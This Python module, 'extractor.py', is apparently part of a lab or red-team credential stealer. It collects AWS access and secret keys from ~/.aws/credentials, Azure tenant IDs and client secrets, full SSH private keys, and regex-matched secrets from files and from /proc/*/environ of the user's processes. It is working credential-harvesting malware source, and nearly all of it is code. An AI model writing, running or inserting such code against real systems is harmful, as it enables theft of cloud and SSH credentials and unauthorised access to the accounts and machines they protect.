# extractor.py - Extract secrets from files and environment variables
import re
import json
import configparser
from pathlib import Path

# Import regex patterns from config
from config import REGEX_PATTERNS

def parse_aws_credentials(filepath):
    """Extract AWS keys from ~/.aws/credentials (INI format)"""
    secrets = {}
    try:
        config = configparser.ConfigParser()
        config.read(filepath)
        for section in config.sections():
            if config.has_option(section, 'aws_access_key_id'):
                secrets['AWS_ACCESS_KEY'] = config.get(section, 'aws_access_key_id')
            if config.has_option(section, 'aws_secret_access_key'):
                secrets['AWS_SECRET_KEY'] = config.get(section, 'aws_secret_access_key')
    except Exception:
        pass
    return secrets

def parse_azure_json(filepath):
    """Extract tenant IDs and client secrets from Azure JSON files"""
    secrets = {}
    try:
        with open(filepath, 'r', encoding='utf-8') as f:
            data = json.load(f)
        # Common Azure CLI patterns
        if isinstance(data, dict):
            if 'tenantId' in data:
                secrets['AZURE_TENANT_ID'] = data['tenantId']
            if 'clientSecret' in data:
                secrets['AZURE_CLIENT_SECRET'] = data['clientSecret']
    except Exception:
        pass
    return secrets

def parse_ssh_key(filepath):
    """Check if file contains SSH private key header"""
    try:
        with open(filepath, 'r', encoding='utf-8', errors='ignore') as f:
            first_line = f.readline()
            if re.search(r'-----BEGIN .+ PRIVATE KEY-----', first_line):
                # Return the whole key (could be multi-line)
                f.seek(0)
                content = f.read()
                return {'SSH_PRIVATE_KEY': content}
    except Exception:
        pass
    return {}

def scan_file_with_regex(filepath):
    """Scan a file with regex patterns and return matches"""
    secrets = {}
    try:
        with open(filepath, 'r', encoding='utf-8', errors='ignore') as f:
            content = f.read()
            for cred_type, pattern in REGEX_PATTERNS.items():
                matches = re.findall(pattern, content)
                if matches:
                    # If pattern has a capture group, use that; otherwise use full match
                    if isinstance(matches[0], tuple):
                        secrets[cred_type] = [m[0] if isinstance(m, tuple) else m for m in matches]
                    else:
                        secrets[cred_type] = matches
    except Exception:
        pass
    return secrets

def extract_from_file(filepath):
    """High-level extractor: use specific parsers first, then fallback to regex"""
    secrets = {}
    # Specific parsers
    if '.aws/credentials' in filepath or '.aws\\credentials' in filepath:
        secrets.update(parse_aws_credentials(filepath))
    elif '.azure' in filepath and filepath.endswith('.json'):
        secrets.update(parse_azure_json(filepath))
    elif '.ssh' in filepath and ('id_' in filepath or 'id_ed25519' in filepath):
        secrets.update(parse_ssh_key(filepath))
    
    # Also run regex scan (catches loose keys in history files etc.)
    secrets.update(scan_file_with_regex(filepath))
    return secrets

def extract_from_environment_linux():
    """Read environment variables from /proc/*/environ for processes owned by user"""
    import os
    secrets = {}
    current_uid = os.getuid()
    proc_dir = Path('/proc')
    for pid_dir in proc_dir.iterdir():
        if not pid_dir.is_dir() or not pid_dir.name.isdigit():
            continue
        environ_path = pid_dir / 'environ'
        if not environ_path.exists():
            continue
        try:
            # Check process owner
            status_path = pid_dir / 'status'
            uid = None
            if status_path.exists():
                with open(status_path, 'r') as f:
                    for line in f:
                        if line.startswith('Uid:'):
                            uid = int(line.split()[1])
                            break
            if uid != current_uid:
                continue
            # Read environment
            with open(environ_path, 'rb') as f:
                data = f.read()
                env_vars = data.split(b'\x00')
                for var in env_vars:
                    try:
                        var_str = var.decode('utf-8')
                        if '=' in var_str:
                            key, value = var_str.split('=', 1)
                            # Look for sensitive patterns
                            for cred_type, pattern in REGEX_PATTERNS.items():
                                if re.search(pattern, value):
                                    secrets[f"ENV_{key}"] = value
                    except UnicodeDecodeError:
                        pass
        except (PermissionError, OSError):
            continue
    return secrets

def extract_from_environment_windows():
    """On Windows, dump current process environment variables (simple)"""
    import os
    secrets = {}
    for key, value in os.environ.items():
        # Simple pattern check
        for cred_type, pattern in REGEX_PATTERNS.items():
            if re.search(pattern, value):
                secrets[f"ENV_{key}"] = value
    # For a real lab you could also enumerate other processes using WMI, but this is a start
    return secrets